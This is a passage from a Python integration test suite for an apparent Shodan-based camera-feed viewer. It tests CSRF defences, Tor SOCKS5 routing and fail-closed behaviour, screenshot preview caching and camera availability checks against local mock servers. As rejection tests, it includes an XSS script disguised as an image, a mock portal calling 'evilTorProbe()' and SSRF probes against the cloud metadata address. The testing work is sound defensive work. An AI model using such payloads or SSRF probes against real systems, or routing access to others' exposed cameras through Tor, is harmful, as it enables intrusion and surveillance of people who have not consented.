        healed_token = healed_res.json()["csrf_token"]
        assert healed_token != "stale_nonce.invalid_signature", "Expected stale CSRF cookie to be replaced with valid token"

        same_origin_browser_res = await client.post(
            "/api/streams/stop",
            json={"stream_name": "test"},
            headers={"Sec-Fetch-Site": "same-origin", "Origin": "http://127.0.0.1:8000"}
        )
        assert same_origin_browser_res.status_code == 200, "Expected same-origin browser JSON fetch to succeed"

        cross_site_fetch_res = await client.post(
            "/api/streams/stop",
            json={"stream_name": "test"},
            headers={"Sec-Fetch-Site": "cross-site", "X-CSRF-Token": healed_token}
        )
        assert cross_site_fetch_res.status_code == 403, "Expected Sec-Fetch-Site: cross-site to be blocked with 403"
        print("    -> CSRF protection (Origin, Form Content-Type, Double-Submit HMAC, Cookie Self-Healing, Sec-Fetch-Site) verified")

        # 17. Tor Anonymizer Proxy, Circuit Rotation (IsolateSocksAuth), RTSP Bridge & Fail-Closed Protection
        print("[*] Testing Tor Proxy Routing, Circuit Rotation, RTSP Bridge & Fail-Closed (503)...")
        import socket
        from backend.services.tor_service import tor_service
        from backend.services.rtsp_resolver import rtsp_resolver

        client.cookies.clear()
        fresh_csrf_res = await client.get("/api/security/csrf")
        assert fresh_csrf_res.status_code == 200
        tor_csrf_token = fresh_csrf_res.json()["csrf_token"]
        tor_post_headers = {"X-CSRF-Token": tor_csrf_token}
        tor_admin_headers = {**headers, "X-CSRF-Token": tor_csrf_token}

        # 17a. Verify Tor is disabled by default and non-admins cannot see relay/circuit details or toggle Tor
        tor_def_res = await client.get("/api/tor/status")
        assert tor_def_res.status_code == 200
        tor_def_json = tor_def_res.json()
        assert tor_def_json["enabled"] is False, "Tor MUST be disabled by default!"
        assert tor_def_json["circuit_id"] == "hidden", f"Expected redacted circuit_id for non-admin, got {tor_def_json}"
        assert tor_def_json["socks_host"] == "hidden" and tor_def_json["socks_port"] == 0
        health_def_res = await client.get("/api/health")
        assert health_def_res.status_code == 200
        assert health_def_res.json()["tor_enabled"] is False
        assert "tor_circuit_id" not in health_def_res.json(), "Public /api/health must not expose tor_circuit_id!"

        unauth_cfg = await client.post("/api/tor/config", json={"enabled": True}, headers=tor_post_headers)
        assert unauth_cfg.status_code == 401, f"Expected 401 for non-admin /api/tor/config, got {unauth_cfg.status_code}"
        unauth_rot = await client.post("/api/tor/rotate", headers=tor_post_headers)
        assert unauth_rot.status_code == 401, f"Expected 401 for non-admin /api/tor/rotate, got {unauth_rot.status_code}"
        print("    -> Confirmed Tor defaults to OFF, non-admin status is redacted, and Tor toggles/rotations require Admin (401)")

        # Start mock target camera server (handles both HTTP image/portal & RTSP OPTIONS)
        target_hits = 0

        async def handle_tor_target_cam(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal target_hits
            try:
                raw_req = await asyncio.wait_for(reader.read(4096), timeout=3.0)
                if not raw_req:
                    return
                target_hits += 1
                text_req = raw_req.decode("utf-8", errors="ignore")
                first_line = text_req.splitlines()[0] if text_req else ""
                if "RTSP/1.0" in first_line:
                    cseq = "1"
                    for ln in text_req.splitlines():
                        if ln.lower().startswith("cseq:"):
                            cseq = ln.split(":", 1)[1].strip()
                            break
                    rtsp_reply = (
                        f"RTSP/1.0 200 OK\r\n"
                        f"CSeq: {cseq}\r\n"
                        f"Public: DESCRIBE, SETUP, PLAY, TEARDOWN\r\n\r\n"
                    ).encode("ascii")
                    writer.write(rtsp_reply)
                    await writer.drain()
                else:
                    req_path = first_line.split(" ")[1] if len(first_line.split(" ")) >= 2 else "/"
                    if req_path.startswith("/cam.jpg"):
                        hdr = (
                            b"HTTP/1.1 200 OK\r\n"
                            b"Content-Type: image/jpeg\r\n"
                            b"Connection: close\r\n"
                            + f"Content-Length: {len(JPEG_SOI_EOI)}\r\n\r\n".encode()
                        )
                        writer.write(hdr + JPEG_SOI_EOI)
                    else:
                        body = (
                            b"<html><head><title>Tor Cam Portal</title></head>"
                            b"<body><script>evilTorProbe()</script><img src='/cam.jpg'></body></html>"
                        )
                        hdr = (
                            b"HTTP/1.1 200 OK\r\n"
                            b"Content-Type: text/html; charset=utf-8\r\n"
                            b"Connection: close\r\n"
                            + f"Content-Length: {len(body)}\r\n\r\n".encode()
                        )
                        writer.write(hdr + body)
                    await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        # Start local RFC 1928 + RFC 1929 (0x02 Username/Password) Mock SOCKS5 Server
        socks_events = []

        async def _relay_pipe(src: asyncio.StreamReader, dst: asyncio.StreamWriter):
            try:
                while True:
                    chunk = await src.read(4096)
                    if not chunk:
                        break
                    dst.write(chunk)
                    await dst.drain()
            except Exception:
                pass
            finally:
                try:
                    dst.close()
                except Exception:
                    pass

        async def handle_mock_socks5(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            up_writer = None
            try:
                ver_n = await reader.readexactly(2)
                if ver_n[0] != 5:
                    return
                methods = await reader.readexactly(ver_n[1])
                uname = ""
                passwd = ""
                if 0x02 in methods:
                    writer.write(b"\x05\x02")
                    await writer.drain()
                    subver = await reader.readexactly(1)
                    if subver[0] != 1:
                        return
                    ulen = (await reader.readexactly(1))[0]
                    uname = (await reader.readexactly(ulen)).decode("utf-8", errors="ignore")
                    plen = (await reader.readexactly(1))[0]
                    passwd = (await reader.readexactly(plen)).decode("utf-8", errors="ignore")
                    writer.write(b"\x01\x00")
                    await writer.drain()
                elif 0x00 in methods:
                    writer.write(b"\x05\x00")
                    await writer.drain()
                else:
                    writer.write(b"\x05\xff")
                    await writer.drain()
                    return

                req_hdr = await reader.readexactly(4)
                if req_hdr[0] != 5 or req_hdr[1] != 1:
                    writer.write(b"\x05\x07\x00\x01\x00\x00\x00\x00\x00\x00")
                    await writer.drain()
                    return
                atyp = req_hdr[3]
                if atyp == 0x01:
                    dst_host = socket.inet_ntoa(await reader.readexactly(4))
                elif atyp == 0x03:
                    dlen = (await reader.readexactly(1))[0]
                    dst_host = (await reader.readexactly(dlen)).decode("utf-8", errors="ignore")
                elif atyp == 0x04:
                    dst_host = socket.inet_ntop(socket.AF_INET6, await reader.readexactly(16))
                else:
                    writer.write(b"\x05\x08\x00\x01\x00\x00\x00\x00\x00\x00")
                    await writer.drain()
                    return
                dst_port = int.from_bytes(await reader.readexactly(2), "big")
                socks_events.append({
                    "user": uname,
                    "password": passwd,
                    "host": dst_host,
                    "port": dst_port,
                })

                up_reader, up_writer = await asyncio.open_connection(dst_host, dst_port)
                writer.write(b"\x05\x00\x00\x01\x7f\x00\x00\x01\x00\x00")
                await writer.drain()

                await asyncio.gather(
                    _relay_pipe(reader, up_writer),
                    _relay_pipe(up_reader, writer),
                    return_exceptions=True,
                )
            except Exception:
                pass
            finally:
                for w in (writer, up_writer):
                    if w is not None:
                        try:
                            w.close()
                        except Exception:
                            pass

        tor_target_srv = await asyncio.start_server(handle_tor_target_cam, "127.0.0.1", 0)
        tor_cam_port = tor_target_srv.sockets[0].getsockname()[1]
        mock_socks_srv = await asyncio.start_server(handle_mock_socks5, "127.0.0.1", 0)
        mock_socks_port = mock_socks_srv.sockets[0].getsockname()[1]
        tor_test_feed_id = f"test_tor_cam_{tor_cam_port}"

        orig_bypass_loopback = tor_service.bypass_loopback
        tor_service.bypass_loopback = False
        try:
            async with AsyncSessionLocal() as db_sess:
                db_sess.add(CameraFeedModel(
                    id=tor_test_feed_id,
                    ip="127.0.0.1",
                    port=tor_cam_port,
                    product="Tor Test Cam",
                    rtsp_url=f"http://127.0.0.1:{tor_cam_port}/cam.jpg",
                    screenshot_url=f"http://127.0.0.1:{tor_cam_port}/cam.jpg",
                    stream_path=tor_test_feed_id,
                    country_code="DE",
                    country_name="Germany"
                ))
                await db_sess.commit()

            # 17b. Enable Tor pointing to mock SOCKS5 proxy (Admin Only)
            cfg_res = await client.post("/api/tor/config", json={
                "enabled": True,
                "auto_rotate": False,
                "socks_host": "127.0.0.1",
                "socks_port": mock_socks_port,
                "control_port": 9051,
            }, headers=tor_admin_headers)
            assert cfg_res.status_code == 200, f"Tor config enable failed: {cfg_res.text}"
            cfg_json = cfg_res.json()
            assert cfg_json["enabled"] is True and cfg_json["socks_alive"] is True
            gen_initial = cfg_json["circuit_generation"]
            cid_initial = cfg_json["circuit_id"]

            # Non-admin /api/tor/status still redacts circuit_id while Tor is active
            pub_active_st = (await client.get("/api/tor/status")).json()
            assert pub_active_st["enabled"] is True
            assert pub_active_st["circuit_id"] == "hidden"

            # HTTP Stream proxy over SOCKS5 (must NOT expose X-Tor-Circuit header)
            ev_count_before = len(socks_events)
            t_stream_res = await client.get("/api/proxy/stream", params={"url": f"http://127.0.0.1:{tor_cam_port}/cam.jpg"})
            assert t_stream_res.status_code == 200, f"Tor proxied /api/proxy/stream failed: {t_stream_res.text}"
            assert t_stream_res.headers.get("x-tor-routed") == "true"
            assert "x-tor-circuit" not in t_stream_res.headers, "Stream proxy must not leak circuit/relay ID!"
            assert len(socks_events) > ev_count_before, "Expected /api/proxy/stream to traverse SOCKS5"
            first_socks_ev = socks_events[-1]
            assert first_socks_ev["host"] == "127.0.0.1" and first_socks_ev["port"] == tor_cam_port
            assert first_socks_ev["user"].startswith("wc_"), f"Expected IsolateSocksAuth username, got {first_socks_ev}"

            # Isolated Web Portal gateway over SOCKS5 (must NOT expose circuit/relay ID)
            ev_count_before = len(socks_events)
            t_web_res = await client.get(
                "/api/proxy/web",
                params={"url": f"http://127.0.0.1:{tor_cam_port}/", "format": "json"}
            )
            assert t_web_res.status_code == 200, f"Tor proxied /api/proxy/web failed: {t_web_res.text}"
            assert t_web_res.headers.get("x-tor-routed") == "true"
            assert "x-tor-circuit" not in t_web_res.headers
            assert t_web_res.json().get("tor_routed") is True
            assert t_web_res.json().get("tor_circuit_id") is None
            assert len(socks_events) > ev_count_before, "Expected /api/proxy/web to traverse SOCKS5"

            # RTSP prober over SOCKS5
            ev_count_before = len(socks_events)
            rtsp_ok, rtsp_code, _, _, _ = await rtsp_resolver.probe_rtsp_path("127.0.0.1", tor_cam_port, "/h264", timeout=2.0)
            assert rtsp_ok is True and rtsp_code == 200, f"RTSP probe over SOCKS5 failed: code={rtsp_code}"
            assert len(socks_events) > ev_count_before, "Expected RTSP probe to traverse SOCKS5"

            # RTSP Bridge (for MediaMTX) over SOCKS5
            ev_count_before = len(socks_events)
            bridge_port = await tor_service.ensure_rtsp_bridge("test_tor_bridge", "127.0.0.1", tor_cam_port)
            br_reader, br_writer = await asyncio.open_connection("127.0.0.1", bridge_port)
            br_writer.write(b"OPTIONS rtsp://127.0.0.1/h264 RTSP/1.0\r\nCSeq: 77\r\n\r\n")
            await br_writer.drain()
            br_resp = (await asyncio.wait_for(br_reader.read(4096), timeout=2.5)).decode("utf-8", errors="ignore")
            br_writer.close()
            await tor_service.stop_rtsp_bridge("test_tor_bridge")
            assert "RTSP/1.0 200 OK" in br_resp and "CSeq: 77" in br_resp, f"RTSP bridge response invalid: {br_resp}"
            assert len(socks_events) > ev_count_before, "Expected MediaMTX RTSP bridge to traverse SOCKS5"
            print("    -> HTTP stream, Web portal, RTSP prober, and RTSP bridge all routed via Tor SOCKS5 with IsolateSocksAuth")

            # 17c. Circuit rotation increments generation & rotates SOCKS5 IsolateSocksAuth credentials
            rot_res = await client.post("/api/tor/rotate", headers=tor_admin_headers)
            assert rot_res.status_code == 200
            rot_json = rot_res.json()
            assert rot_json["circuit_generation"] > gen_initial
            assert rot_json["circuit_id"] != cid_initial

            await client.get("/api/proxy/stream", params={"url": f"http://127.0.0.1:{tor_cam_port}/cam.jpg"})
            rotated_socks_ev = socks_events[-1]
            assert rotated_socks_ev["user"] != first_socks_ev["user"] or rotated_socks_ev["password"] != first_socks_ev["password"], (
                "Expected rotated SOCKS5 IsolateSocksAuth credentials after /api/tor/rotate"
            )
            print(f"    -> Circuit rotation verified ({cid_initial} -> {rot_json['circuit_id']})")

            # 17d. Fail-closed verification: unreachable SOCKS5 proxy must return 503 with ZERO direct leakage
            mock_socks_srv.close()
            await mock_socks_srv.wait_closed()
            # Reserve an unused ephemeral port then immediately close it so SOCKS5 fails closed
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as tmp_sock:
                tmp_sock.bind(("127.0.0.1", 0))
                closed_socks_port = tmp_sock.getsockname()[1]

            fc_cfg = await client.post("/api/tor/config", json={
                "enabled": True,
                "auto_rotate": False,
                "socks_host": "127.0.0.1",
                "socks_port": closed_socks_port,
                "control_port": 9051,
            }, headers=tor_admin_headers)
            assert fc_cfg.status_code == 200
            assert fc_cfg.json()["socks_alive"] is False

            hits_before_fc = target_hits
            fc_stream_res = await client.get("/api/proxy/stream", params={"url": f"http://127.0.0.1:{tor_cam_port}/cam.jpg"})
            assert fc_stream_res.status_code == 503, f"Expected fail-closed 503 on /api/proxy/stream, got {fc_stream_res.status_code}"
            fc_web_res = await client.get("/api/proxy/web", params={"url": f"http://127.0.0.1:{tor_cam_port}/", "format": "json"})
            assert fc_web_res.status_code == 503, f"Expected fail-closed 503 on /api/proxy/web, got {fc_web_res.status_code}"
            fc_play_res = await client.post("/api/streams/play", json={"feed_id": tor_test_feed_id}, headers=tor_post_headers)
            assert fc_play_res.status_code == 503, f"Expected fail-closed 503 on /api/streams/play, got {fc_play_res.status_code}"
            assert target_hits == hits_before_fc, "Privacy leak: target camera was contacted directly while Tor was fail-closed!"
            print("    -> Fail-closed privacy guarantee verified (HTTP 503 & 0 direct leak hits when SOCKS5 offline)")
        finally:
            try:
                await client.post("/api/feeds/batch-delete", json={"feed_ids": [tor_test_feed_id]}, headers=tor_admin_headers)
            except Exception:
                pass
            tor_service.bypass_loopback = orig_bypass_loopback
            await tor_service.update_config(
                enabled=False,
                auto_rotate=True,
                socks_host="127.0.0.1",
                socks_port=9050,
                control_port=9051,
            )
            await tor_service.shutdown()
            tor_target_srv.close()
            await tor_target_srv.wait_closed()
            try:
                mock_socks_srv.close()
                await mock_socks_srv.wait_closed()
            except Exception:
                pass

        # 18. Shodan Screenshot Preview Proxy & SQLite Image-Bytes Persistence (/api/proxy/preview)
        print("[*] Testing Shodan Screenshot Preview Proxy & SQLite Image-Bytes Storage (/api/proxy/preview)...")
        from backend.services.shodan_service import shodan_service
        from backend.database import delete_stored_previews_for_endpoints, get_stored_preview

        shodan_preview_hits = 0

        async def handle_mock_shodan_img(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal shodan_preview_hits
            try:
                raw_req = await asyncio.wait_for(reader.read(4096), timeout=2.0)
                text_req = raw_req.decode("utf-8", errors="ignore")
                first_line = text_req.splitlines()[0] if text_req else ""
                req_path = first_line.split(" ")[1] if len(first_line.split(" ")) >= 2 else "/"
                shodan_preview_hits += 1

                if req_path == "/host/93.66.40.62/image?p=8050":
                    hdr = (
                        b"HTTP/1.1 200 OK\r\n"
                        b"Content-Type: image/jpeg\r\n"
                        b"Connection: close\r\n"
                        + f"Content-Length: {len(JPEG_SOI_EOI)}\r\n\r\n".encode()
                    )
                    writer.write(hdr + JPEG_SOI_EOI)
                elif req_path == "/host/93.66.40.62/image?p=554":
                    writer.write(
                        b"HTTP/1.1 302 Found\r\nLocation: /login\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    )
                elif req_path == "/host/93.66.40.62/image?p=8080":
                    bad_body = b"<html><script>alert('xss')</script></html>"
                    hdr = (
                        b"HTTP/1.1 200 OK\r\n"
                        b"Content-Type: image/jpeg\r\n"
                        b"Connection: close\r\n"
                        + f"Content-Length: {len(bad_body)}\r\n\r\n".encode()
                    )
                    writer.write(hdr + bad_body)
                elif req_path == "/host/93.66.40.62/image?p=443":
                    writer.write(b"HTTP/1.1 403 Forbidden\r\nContent-Type: text/html\r\nContent-Length: 9\r\nConnection: close\r\n\r\nForbidden")
                elif req_path.startswith("/shodan/host/93.66.40.62"):
                    import json as _json
                    api_payload = _json.dumps({
                        "ip_str": "93.66.40.62",
                        "data": [
                            {
                                "port": 443,
                                "opts": {
                                    "screenshot": {
                                        "data": base64.b64encode(JPEG_SOI_EOI).decode("ascii"),
                                        "mime": "image/jpeg",
                                    }
                                },
                            }
                        ],
                    }).encode("utf-8")
                    hdr = (
                        b"HTTP/1.1 200 OK\r\n"
                        b"Content-Type: application/json\r\n"
                        b"Connection: close\r\n"
                        + f"Content-Length: {len(api_payload)}\r\n\r\n".encode()
                    )
                    writer.write(hdr + api_payload)
                else:
                    writer.write(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        mock_shodan_srv = await asyncio.start_server(handle_mock_shodan_img, "127.0.0.1", 0)
        mock_shodan_port = mock_shodan_srv.sockets[0].getsockname()[1]
        orig_web_base = shodan_service.web_base_url
        orig_api_base = shodan_service.base_url
        orig_api_key = shodan_service.api_key
        shodan_service.web_base_url = f"http://127.0.0.1:{mock_shodan_port}"
        shodan_service.base_url = f"http://127.0.0.1:{mock_shodan_port}"
        shodan_service.clear_preview_cache()
        async with AsyncSessionLocal() as db_sess:
            await delete_stored_previews_for_endpoints(db_sess, [("93.66.40.62", 8050), ("93.66.40.62", 443)])
        try:
            # 18a. Valid JPEG screenshot via ip & port (fetched once from Shodan and persisted to SQLite)
            prev_ok = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 8050})
            assert prev_ok.status_code == 200, f"Expected 200 for Shodan preview, got {prev_ok.status_code}: {prev_ok.text}"
            assert prev_ok.headers.get("content-type", "").startswith("image/jpeg")
            assert prev_ok.headers.get("x-preview-source") == "shodan"
            assert prev_ok.content == JPEG_SOI_EOI
            assert shodan_preview_hits == 1

            async with AsyncSessionLocal() as db_sess:
                stored_row = await get_stored_preview(db_sess, "93.66.40.62", 8050)
                assert stored_row is not None and stored_row.image_bytes == JPEG_SOI_EOI, "Expected image bytes persisted in SQLite!"

            # 18b. Even after clearing RAM cache, second request serves persisted image bytes from SQLite with 0 upstream hits
            shodan_service.clear_preview_cache()
            prev_db = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 8050})
            assert prev_db.status_code == 200 and prev_db.content == JPEG_SOI_EOI
            assert prev_db.headers.get("x-preview-source", "").startswith("database:"), (
                f"Expected database preview source, got {prev_db.headers.get('x-preview-source')}"
            )
            assert shodan_preview_hits == 1, f"Expected SQLite DB hit without upstream fetch, got {shodan_preview_hits} upstream hits"

            # 18c. Feed ID lookup & has_preview metadata flag + ?refresh=true force re-fetch
            if sample_feed["ip"] == "93.66.40.62" and int(sample_feed["port"]) == 8050:
                prev_fid = await client.get("/api/proxy/preview", params={"feed_id": sample_feed["id"]})
                assert prev_fid.status_code == 200 and prev_fid.content == JPEG_SOI_EOI
                feed_meta = (await client.get(f"/api/feeds/{sample_feed['id']}")).json()
                assert feed_meta.get("has_preview") is True, f"Expected has_preview=True on feed metadata, got {feed_meta}"

            prev_refresh = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 8050, "refresh": "true"})
            assert prev_refresh.status_code == 200 and prev_refresh.headers.get("x-preview-source") == "shodan"
            assert shodan_preview_hits == 2, f"Expected refresh=true to fetch upstream, got {shodan_preview_hits} hits"

            # 18d. /login redirect, disguised HTML payload, and 404 return clean 404
            prev_login = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 554})
            assert prev_login.status_code == 404, f"Expected 404 for /login redirect, got {prev_login.status_code}"
            prev_html = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 8080})
            assert prev_html.status_code == 404, f"Expected 404 for HTML disguised as image, got {prev_html.status_code}"
            prev_missing = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 8081})
            assert prev_missing.status_code == 404

            # 18e. SSRF protection rejects cloud metadata and hostnames
            ssrf_prev_1 = await client.get("/api/proxy/preview", params={"ip": "169.254.169.254", "port": 80})
            assert ssrf_prev_1.status_code == 403
            ssrf_prev_2 = await client.get("/api/proxy/preview", params={"ip": "localhost", "port": 80})
            assert ssrf_prev_2.status_code == 403

            # 18f. Upstream 403 Forbidden (VPS/Cloudflare block) returns 403 without API key,
            # and falls back to official Shodan API (/shodan/host/{ip}) when API key is configured
            shodan_service.api_key = None
            shodan_service.clear_preview_cache()
            prev_403 = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 443})
            assert prev_403.status_code == 403 and prev_403.json().get("reason") == "upstream_forbidden"

            shodan_service.api_key = "test-api-key"
            prev_api_fb = await client.get("/api/proxy/preview", params={"ip": "93.66.40.62", "port": 443})
            assert prev_api_fb.status_code == 200 and prev_api_fb.content == JPEG_SOI_EOI
            print("    -> Shodan preview proxy, TTL cache, HTML/login rejection, 403/API fallback, and SSRF protection verified")
        finally:
            await shodan_service.aclose()
            async with AsyncSessionLocal() as db_sess:
                await delete_stored_previews_for_endpoints(db_sess, [("93.66.40.62", 8050), ("93.66.40.62", 443)])
            shodan_service.web_base_url = orig_web_base
            shodan_service.base_url = orig_api_base
            shodan_service.api_key = orig_api_key
            shodan_service.clear_preview_cache()
            mock_shodan_srv.close()
            await mock_shodan_srv.wait_closed()

        # 19. Shodan InternetDB On-Click Availability Check (/api/streams/play -> availability_status)
        print("[*] Testing Shodan InternetDB On-Click Availability Check...")

        idb_mode = {"ports": []}
        idb_hits = 0

        async def handle_mock_idb(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal idb_hits
            try:
                await asyncio.wait_for(reader.read(2048), timeout=2.0)
                idb_hits += 1
                if idb_mode["ports"] is None:
                    writer.write(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                elif idb_mode["ports"] == "error":
                    writer.write(b"HTTP/1.1 503 Service Unavailable\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                else:
                    import json as _json
                    body = _json.dumps({"ip": "127.0.0.1", "ports": idb_mode["ports"]}).encode("utf-8")
                    writer.write(
                        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nConnection: close\r\n"
                        + f"Content-Length: {len(body)}\r\n\r\n".encode()
                        + body
                    )
                await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        async def handle_idb_cam(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            try:
                data = await asyncio.wait_for(reader.read(2048), timeout=2.0)
                req_text = data.decode("utf-8", errors="ignore")
                first_line = req_text.splitlines()[0] if req_text else ""
                if "RTSP/1.0" in first_line:
                    writer.write(b"RTSP/1.0 200 OK\r\nCSeq: 1\r\nContent-Length: 0\r\n\r\n")
                else:
                    hdr = (
                        b"HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nConnection: close\r\n"
                        + f"Content-Length: {len(JPEG_SOI_EOI)}\r\n\r\n".encode()
                    )
                    writer.write(hdr + JPEG_SOI_EOI)
                await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        idb_srv = await asyncio.start_server(handle_mock_idb, "127.0.0.1", 0)
        idb_port = idb_srv.sockets[0].getsockname()[1]
        idb_cam_srv = await asyncio.start_server(handle_idb_cam, "127.0.0.1", 0)
        idb_cam_port = idb_cam_srv.sockets[0].getsockname()[1]
        idb_feed_id = f"test_idb_cam_{idb_cam_port}"

        orig_idb_base = shodan_service.internetdb_base_url
        shodan_service.internetdb_base_url = f"http://127.0.0.1:{idb_port}"
        shodan_service.clear_internetdb_cache()
        try:
            async with AsyncSessionLocal() as db_sess:
                db_sess.add(CameraFeedModel(
                    id=idb_feed_id,
                    ip="127.0.0.1",
                    port=idb_cam_port,
                    product="InternetDB Test Cam",
                    rtsp_url=f"http://127.0.0.1:{idb_cam_port}/snap.jpg",
                    stream_path=idb_feed_id,
                    country_code="IT",
                    country_name="Italy",
                ))
                await db_sess.commit()

            # 19a. Real TCP port_ok=True overrides negative InternetDB list -> NOT blocked as unavailable
            idb_mode["ports"] = [80, 443]
            play_neg = await client.post("/api/streams/play", json={"feed_id": idb_feed_id}, headers=tor_post_headers)
            assert play_neg.status_code == 200
            assert play_neg.json().get("status") == "http_stream", play_neg.json()
            assert play_neg.json().get("availability_status") == "unknown", play_neg.json()
            feed_after_neg = (await client.get(f"/api/feeds/{idb_feed_id}")).json()
            assert feed_after_neg["availability_status"] == "unknown"
            assert idb_hits == 1

            # 19b. InternetDB returns camera's port open -> marked available in DB
            shodan_service.clear_internetdb_cache()
            idb_mode["ports"] = [idb_cam_port]
            play_pos = await client.post("/api/streams/play", json={"feed_id": idb_feed_id}, headers=tor_post_headers)
            assert play_pos.status_code == 200
            assert play_pos.json().get("availability_status") == "available", play_pos.json()
            feed_after_pos = (await client.get(f"/api/feeds/{idb_feed_id}")).json()
            assert feed_after_pos["availability_status"] == "available"

            # 19c. Real TCP port_ok=True with InternetDB 404 still allows stream (not overwritten to unavailable)
            shodan_service.clear_internetdb_cache()
            idb_mode["ports"] = None
            play_404 = await client.post("/api/streams/play", json={"feed_id": idb_feed_id}, headers=tor_post_headers)
            assert play_404.status_code == 200
            assert play_404.json().get("status") == "http_stream", play_404.json()
            assert play_404.json().get("availability_status") != "unavailable", play_404.json()

            # 19c-bis. Ambiguous tor_exit_rejected + negative InternetDB marks unavailable in DB
            shodan_service.clear_internetdb_cache()
            idb_mode["ports"] = [80, 443]
            orig_check_port = tor_service.check_port_reachable
            async def _fake_exit_rejected(*args, **kwargs):
                return False, "tor_exit_rejected"
            tor_service.check_port_reachable = _fake_exit_rejected
            try:
                play_exit_rej = await client.post("/api/streams/play", json={"feed_id": idb_feed_id}, headers=tor_post_headers)
                assert play_exit_rej.status_code == 200
                assert play_exit_rej.json().get("availability_status") == "unavailable", play_exit_rej.json()
                feed_after_rej = (await client.get(f"/api/feeds/{idb_feed_id}")).json()
                assert feed_after_rej["availability_status"] == "unavailable"
            finally:
                tor_service.check_port_reachable = orig_check_port

            # 19d. Case A HTTP offline after TCP SYN pass + InternetDB available -> marked unavailable in DB
            async def handle_drop_tcp(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
                try:
                    writer.close()
                    await writer.wait_closed()
                except Exception:
                    pass

            drop_http_srv = await asyncio.start_server(handle_drop_tcp, "127.0.0.1", 0)
            drop_http_port = drop_http_srv.sockets[0].getsockname()[1]
            drop_http_id = f"test_drop_http_{drop_http_port}"

            drop_rtsp_srv = await asyncio.start_server(handle_drop_tcp, "127.0.0.1", 0)
            drop_rtsp_port = drop_rtsp_srv.sockets[0].getsockname()[1]
            drop_rtsp_id = f"test_drop_rtsp_{drop_rtsp_port}"

            try:
                async with AsyncSessionLocal() as db_sess:
                    db_sess.add(CameraFeedModel(
                        id=drop_http_id,
                        ip="127.0.0.1",
                        port=drop_http_port,
                        product="Drop HTTP Cam",
                        rtsp_url=f"http://127.0.0.1:{drop_http_port}/",
                        stream_path=drop_http_id,
                        country_code="IT",
                        country_name="Italy",
                    ))
                    db_sess.add(CameraFeedModel(
                        id=drop_rtsp_id,
                        ip="127.0.0.1",
                        port=drop_rtsp_port,
                        product="Drop RTSP Cam",
                        rtsp_url=f"rtsp://127.0.0.1:{drop_rtsp_port}/",
                        stream_path=drop_rtsp_id,
                        country_code="IT",
                        country_name="Italy",
                    ))
                    await db_sess.commit()

                shodan_service.clear_internetdb_cache()
                idb_mode["ports"] = [drop_http_port, drop_rtsp_port, idb_cam_port]

                res_drop_http = await client.post("/api/streams/play", json={"feed_id": drop_http_id}, headers=tor_post_headers)
                assert res_drop_http.status_code == 200
                j_http = res_drop_http.json()
                assert j_http["status"] == "offline", j_http
                assert j_http["availability_status"] == "unavailable", j_http
                feed_http_db = (await client.get(f"/api/feeds/{drop_http_id}")).json()
                assert feed_http_db["availability_status"] == "unavailable", feed_http_db

                # 19e. Case B RTSP offline after TCP SYN pass + InternetDB available -> marked unavailable in DB
                res_drop_rtsp = await client.post("/api/streams/play", json={"feed_id": drop_rtsp_id}, headers=tor_post_headers)
                assert res_drop_rtsp.status_code == 200
                j_rtsp = res_drop_rtsp.json()
                assert j_rtsp["status"] == "offline", j_rtsp
                assert j_rtsp["availability_status"] == "unavailable", j_rtsp
                feed_rtsp_db = (await client.get(f"/api/feeds/{drop_rtsp_id}")).json()
                assert feed_rtsp_db["availability_status"] == "unavailable", feed_rtsp_db

                # 19f. POST /api/feeds/{id}/availability marks runtime-offline feed unavailable in DB
                shodan_service.clear_internetdb_cache()
                play_reavail = await client.post("/api/streams/play", json={"feed_id": idb_feed_id}, headers=tor_post_headers)
                assert play_reavail.status_code == 200
                assert play_reavail.json().get("availability_status") == "available"

                rt_rep = await client.post(
                    f"/api/feeds/{idb_feed_id}/availability",
                    json={"availability_status": "unavailable"},
                    headers=tor_post_headers,
                )
                assert rt_rep.status_code == 200, rt_rep.text
                assert rt_rep.json()["availability_status"] == "unavailable"
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "unavailable"

                # 19h. Unavailable camera recovers back to available when live stream or availability check succeeds
                rt_rec = await client.post(
                    f"/api/feeds/{idb_feed_id}/availability",
                    json={"availability_status": "available"},
                    headers=tor_post_headers,
                )
                assert rt_rec.status_code == 200, rt_rec.text
                assert rt_rec.json()["availability_status"] == "available"
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "available"

                from sqlalchemy import select
                async with AsyncSessionLocal() as db_sess:
                    res_f = await db_sess.execute(select(CameraFeedModel).where(CameraFeedModel.id == idb_feed_id))
                    row_f = res_f.scalar_one()
                    row_f.availability_status = "unavailable"
                    await db_sess.commit()

                proxy_stream_ok = await client.get(f"/api/proxy/stream?feed_id={idb_feed_id}")
                assert proxy_stream_ok.status_code == 200
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "available"

